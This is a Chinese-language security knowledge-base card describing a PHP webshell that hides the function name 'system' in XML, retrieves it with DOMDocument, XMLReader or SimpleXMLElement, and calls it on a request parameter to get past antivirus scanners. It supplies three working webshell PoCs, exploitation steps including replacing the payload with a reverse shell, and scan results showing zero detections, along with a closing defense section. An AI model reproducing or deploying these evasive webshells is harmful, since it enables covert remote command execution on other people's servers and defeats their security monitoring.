---
id: web-php-rce-webshell-xml-parser-dynamic-call-av-bypass
title: PHP WebShell 免杀：函数名藏进 XML（DOMDocument/DOMXPath、XMLReader、SimpleXMLElement）解析后以变量函数调用 system
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-xml-parser-function-name-carrier-variable-call-evasion
tags:
- php
- webshell
- av-bypass
- obfuscation
- dynamic-call
- xml
- domdocument
- xmlreader
- simplexml
- static-detection-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1035
  verified_at: '2026-12-10T08:59:18+08:00'
  notes: 已对照原文全文与9张截图核对：DOMDocument+DOMXPath/XMLReader/SimpleXMLElement 三种变体代码与原文一致，($key)($_GET[a]) 变量函数调用一致；img01 证实 172.16.39.81/a.php?a=calc 弹出计算器且 age 未定义函数报 Fatal error（与卡内说明一致）；img02 WD 0 threats/2 files、img03 阿里云 WHITE 正常、img04 D盾 v2.1.8.1 可疑0、img05 SHELLPUB/河马 safe、img06 VT 0/62 916B、img07 360 0威胁、img08 微步 0/26 1001B 且XGPT仅提示XML注入、img09 长亭无风险，检测对照全部属实。dedup 非自比候选（iterator 分段重组、逐位取反、回调包装、ROT13 等）载体与拆分方式不同，非同链，XML 数据承载为独立手法；dup-scan.json 未涉及。原文 PHP8.2.9/7.3.4 为测试环境，未设 affected_versions；无 sources/URL 残留。
url: /docs/web/php/rce/web-php-rce-webshell-xml-parser-dynamic-call-av-bypass/
draft: false
kb_aliases:
- XML 变形 webshell 免杀
- DOMDocument webshell 免杀
- DOMXPath 取函数名动态调用
- XMLReader webshell
- SimpleXMLElement 免杀 webshell
- 变量函数 XML 藏 system
- PHP 解析类绕静态查杀
---

## 一句话结论

把要执行的函数名（如 `system`）当作 XML 文档的文本数据，交给 PHP 的 XML 处理类（`DOMDocument` + `DOMXPath`、`XMLReader`、`SimpleXMLElement`）解析后取出，再用变量函数 `($key)($_GET['a'])` 动态调用，即可得到一个在 WD、阿里云、D盾、河马、VirusTotal（0/62）、360、微步（0/26）、长亭等查杀引擎下均未报毒的 PHP WebShell（PHP 8.2.9 与 7.3.4 实测执行成功）。

## 原理

- **PHP 变量函数**：PHP 支持 `$f($arg)` 形式按变量值调用函数，即 `($key)($_GET['a'])` 等价于“执行 `$key` 指向的函数并把 `$_GET['a']` 作为参数”。因此只要能让 `$key` 在运行时等于 `system`，就能命令执行，源码中不会出现 `system(` 与超全局变量直接拼接的形态。
- **函数名藏进 XML 数据**：函数名不是写在 PHP 字符串常量或经过编码/拼接，而是作为 XML 文档的文本内容存在（`<key>system</key>`、元素名 `<system>`、或任意节点值）。通过 XML 解析类读取：
  - `DOMDocument::loadXML` + `DOMXPath::query('//item')` 遍历节点，`->item(0)->textContent` 取出 `system`；
  - `XMLReader::xml` 逐节点读取，`$reader->value` 取出文本 `system`；
  - `SimpleXMLElement` 构造解析后 `foreach ($xml as $key => $value)` 直接拿到元素名 `system`。
  再以 `($key)($_GET['a'])` 调用。静态查杀要在 AST/数据流上跟踪“XML 文本 → 变量 → 变量函数调用”这条链，才能发现危险调用；多数引擎只做函数名/危险 API + 超全局变量的模式匹配，看到的是一个 XML 解析程序，因而漏报。
- **为什么绕过成立**：WebShell 查杀的典型规则是“危险函数（system/assert/eval/…）附近出现 `$_GET/$_POST/REQUEST`”，或对已知混淆（base64/rot13/gzinflate/字符串拼接）做特征匹配。该手法用两段“正常代码”拆分危险语义：第一段是合法的 XML 解析（DOM/XMLReader/SimpleXML 本身无恶意），第二段是合法的变量函数调用（`($var)(...)` 是语言特性，单独出现也无特征）；引擎还必须理解 XML DOM 文本内容会被 XPath/遍历取回，才能把两段连起来。文章实测 8 类引擎均未识别，微步沙箱的 AI 样本解读也只把它解读为“XML 解析示例、可能存在 XML 注入”，侧面说明语义层也没看出后门。
- **可利用性**：`DOMDocument`/`DOMXPath`/`XMLReader`/`SimpleXMLElement` 属于 PHP 默认常见扩展（DOM/XMLReader/SimpleXML，libxml 依赖），普通主机上普遍可用；无需额外组件，webshell 体积极小（文章样本约 916B~1001B）。

## 触发条件

- 攻击者可向目标写入/上传一个 `.php` 文件（文件上传、任意文件写、编辑器/备份还原、日志包含等），且路径可被 Web 访问。
- PHP 启用了 `dom`/`xmlreader`/`simplexml` 扩展（默认发行版通常具备）；`system` 等目标函数未被 `disable_functions` 禁用。
- 查杀引擎/沙箱只做静态模式匹配或简单语义分析，不跟踪 XML 解析结果到变量函数调用的数据流。
- 攻击者可通过参数（如 `?a=calc`）控制被调用函数的实参；调用发生的 PHP 版本支持变量函数（PHP 7/8 均支持）。

## 利用步骤

1. 编写承载函数名的 XML 字符串，并选择一种 XML 解析类取出函数名（DOMDocument+DOMXPath / XMLReader / SimpleXMLElement）。
2. 将取出的值作为变量函数调用，实参取自请求参数：`($key)($_GET['a'])`；为降低误触可只对目标节点调用或加键名判断。
3. 将代码保存为 `.php` 上传/写入目标站点可访问路径；请求 `a.php?a=calc`（Windows）或 `?a=id`（Linux）验证执行。
4. 按需替换 payload（如写文件、反弹 shell），或换成其他 XML 处理类/其他承载载体批量试免杀。
5. 验证点：命令输出/弹窗出现，且上传前后主流引擎扫描均为“无风险”（文章对照了 WD、阿里云、D盾、河马、SHELLPUB、VirusTotal、360、微步、长亭）。

## PoC

DOMDocument + DOMXPath 版本（原文可执行样例）：

```php
<?php
$dom = new DOMDocument();
$dom->loadXML('<?xml version="1.0" encoding="UTF-8"?>
<data>
  <item><key>system</key></item>
  <item><key>age</key><value>30</value></item>
</data>');
$xpath = new DOMXPath($dom);
$items = $xpath->query('//item');
foreach ($items as $item) {
    $key = $xpath->query('key', $item)->item(0)->textContent;
    ($key)($_GET['a']);
}
```

XMLReader 版本（函数名取 `$reader->value`）：

```php
<?php
$reader = new XMLReader();
$reader->xml('<root><item><key1>system</key1></item></root>');
while ($reader->read()) {
    if ($reader->nodeType === XMLReader::ELEMENT) {
        if ($reader->read() && $reader->nodeType === XMLReader::TEXT) {
            ($reader->value)($_GET["a"]);
        }
    }
}
$reader->close();
```

SimpleXMLElement 版本（函数名来自元素名）：

```php
<?php
$xml = new SimpleXMLElement('<?xml version="1.0" encoding="UTF-8"?><root><system>a</system></root>');
foreach ($xml as $key => $value) {
    ($key)($_GET["a"]);
}
```

请求 `a.php?a=calc` 即弹出计算器（文章在 PHP 8.2.9/7.3.4 实测；样本里第二个键 `age` 触发 `Call to undefined function age()` 的 Fatal error，但 `system('calc')` 已先执行）。

## 变体与关联

- 变体：承载载体可换——函数名可放在 XML 元素名、属性值、CDATA、注释或实体中；解析类可换 `dom_import_simplexml`、`xml_parse`（expat）等；也可把 XML 换成 JSON/INI/YAML 等其他“数据即代码”的解析路径，思路相同。
- 变体：调用点可再包一层（`call_user_func($key, $_GET['a'])`、`array_map`、回调数组 `[$obj, $key]`），或对 `$key` 做白名单校验 `in_array($key,['system'])` 降低可疑度。
- 关联 [[web-php-rce-webshell-string-not-dynamic-call-av-bypass]]（函数名经按位取反/可变变量重建）、[[web-php-rce-webshell-oop-wrapper-reflection-trait-evasion]]（反射/newInstance/__invoke 包装动态调用）、[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名分片重建 + 冷门回调 sink）、[[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]]（正则拦 `$变量(...)` 时用 call_user_func_array 绕过）、[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]（语法结构嵌套）。本卡差异：危险函数名不在 PHP 代码的任何字符串/表达式中，而是作为 XML 文档数据由解析类取回，绕过依赖“代码内危险函数名 + 超全局变量”模式的引擎。
- 关联 [[web-php-native-class-simplexml-xxe-datalisurl]]、[[web-generic-xxe-php-libxml-noent-inband-file-read]]：同样使用 XML 类，但那两张卡利用的是外部实体解析（XXE），本卡只是把解析结果当函数名，不依赖外部实体。
- 边界：`disable_functions` 一旦禁用 `system` 等目标函数，变量函数调用同样失败；开启强制 WAF 语义分析、RASP 或对“变量函数调用 + 请求参数”做运行时监控的环境可拦截。

## 检测与防御

- 静态分析：对 XML 解析 API（`DOMDocument::loadXML`、`DOMXPath::query`、`XMLReader::read/value/name`、`SimpleXMLElement` 构造/遍历、`simplexml_load_string`、`xml_parse`）的返回值做数据流跟踪，凡流向变量函数调用/`call_user_func(_array)`/`array_map`/`preg_replace_callback` 等动态调用的，按可疑处理；当前多数引擎的正则规则无法覆盖该组合。
- 代码特征：同时出现“XML 文档里恰好是函数名（system/exec/passthru/shell_exec/assert）”，且被 `foreach`/`XPath`/`XMLReader` 取出后以 `($变量)(...)` 调用的文件应重点人工复核。
- 运行时：启用 `disable_functions`（system/exec/shell_exec/passthru/popen/proc_open 等）；`open_basedir` 限制；RASP/EDR 对“命令执行函数由请求参数间接触发”的调用栈做监控；Web 目录文件完整性监控与上传白名单。
- 检测结果对照（文章实测）：Windows Defender 自定义扫描 0 威胁、阿里云检测引擎 WHITE/正常、D盾 v2.1.8.1 0 个可疑、河马/SHELLPUB safe、VirusTotal 0/62、360 自定义扫描 0 项、微步沙箱 0/26（AI 解读仅提示 XML 注入）、长亭 WebShell 检测“无风险”。说明不能依赖单一静态引擎，需以语义/数据流方案补充。
